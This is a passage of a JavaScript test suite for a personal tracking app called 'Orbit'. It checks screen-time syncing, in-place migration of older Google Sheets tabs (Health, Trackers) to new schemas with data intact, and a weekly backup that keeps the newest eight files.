    push(`# ${day(-1)}\nInstagram | 5m\n# ${day(-2)}\nInstagram | 5m`)
    push(`# ${day(-3)}\nInstagram | 5m`)
    const st = sync({ since: 0 }).screen
    assert.deepEqual([st.enabled, st.latest, st.days, st.skipped], [true, day(-1), 1, 0])
    assert.equal(typeof st.lastRun, 'number')
    assert.equal(/instagram/i.test(w.props.get('ORBIT_SCREEN_STATUS')), false)
  })

  test('an Orbit DB from before milestone 12 gets the Screen time tab', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    const book = w.books.get(w.props.get('ORBIT_SHEET_ID'))
    book.sheets = book.sheets.filter((s) => s.properties.title !== 'Screen time')
    makeKey()
    assert.equal(push(`# ${day(-1)}\nNotes | 14m`).written, 1)
    assert.deepEqual(col('Screen time', 'Top apps (min)'), ['Notes 14'])
    assert.deepEqual(col('Entries', 'id'), ['e1'])
  })
})

describe('schema', () => {
  test('an older Health tab gets the new columns in place, data intact', () => {
    sync({ push: { health: [{ date: '2026-11-30', sleepMin: 420, efficiency: 91, napMin: 20, restingHr: 54, source: 'manual', updatedAt: 5, deleted: 0 }] } })
    // turn the tab back into the milestone-5 layout (14 readable columns)
    const cells = w.cells('Health')
    const idx = ['Efficiency (%)', 'Naps (min)', 'Breathing (/min)', 'Skin temp Δ (°C)'].map((h) => header('Health').indexOf(h))
    cells.forEach((line) => line.splice(idx[0], idx.length))
    w.tabs().find((t) => t.title === 'Health').gridProperties.columnCount -= idx.length
    w.props.delete('ORBIT_SCHEMA')
    assert.equal(header('Health').indexOf('id'), 14)

    const r = sync({ since: 0 })
    assert.equal(r.changes.health[0].efficiency, 91)
    assert.equal(header('Health').indexOf('id'), 18)
    assert.equal(hcol('2026-11-30', 'Efficiency (%)'), 91)
    assert.equal(hcol('2026-11-30', 'Naps (min)'), 20)
    assert.equal(hcol('2026-11-30', 'Source'), 'manual')
    assert.equal(hcol('2026-11-30', 'Resting HR'), 54)
    assert.equal(w.props.get('ORBIT_SCHEMA'), '3')
    const writes = w.calls.valueWrites.length
    sync({ since: 0 })
    assert.equal(w.calls.valueWrites.length, writes, 'migrates once')
  })
})

describe('schema 3', () => {
  test('an older Trackers tab gets the Every column in place, data intact', () => {
    sync({ push: { areas: [area('a1', 'Home')], trackers: [tracker('t1', 'Haircut', 'a1', 1000, { kind: 'check', archived: true, every: { n: 5, unit: 'week' } })] } })
    // turn the tab back into the layout before milestone 10 (7 readable columns)
    const at = header('Trackers').indexOf('Every')
    w.cells('Trackers').forEach((line) => line.splice(at, 1))
    w.tabs().find((t) => t.title === 'Trackers').gridProperties.columnCount -= 1
    w.props.set('ORBIT_SCHEMA', '2')
    assert.equal(header('Trackers').indexOf('id'), 7)

    const r = sync({ since: 0 })
    assert.equal(r.changes.trackers[0].every.n, 5)
    assert.equal(header('Trackers').indexOf('id'), 8)
    assert.deepEqual(col('Trackers', 'Every'), ['every 5 weeks'])
    assert.deepEqual(col('Trackers', 'Archived'), ['yes'])
    assert.equal(w.props.get('ORBIT_SCHEMA'), '3')
  })
})

describe('backup', () => {
  test('writes every record into Orbit/Backups and keeps the newest 8 files', () => {
    sync({ push: { areas: [area('a1', 'Study')], entries: [entry('e1', 't1', '2026-12-01', 30)], goals: [{ id: 'g1', title: 'C1', kind: 'milestone', updatedAt: 5, deleted: 0 }] } })
    for (let i = 0; i < 10; i++) w.ctx.weeklyBackup()
    const backups = [...w.files.values()].find((f) => f.name === 'Backups')
    assert.equal(w.files.get(backups.parents[0]).name, 'Orbit')
    const kept = [...w.files.values()].filter((f) => f.parents.includes(backups.id) && !f.trashed)
    assert.equal(kept.length, 8)
    const data = JSON.parse(kept.at(-1).content)
    assert.equal(data.tables.entries[0].id, 'e1')
    assert.equal(data.tables.areas[0].name, 'Study')
    assert.equal(data.tables.goals[0].title, 'C1')
  })
})
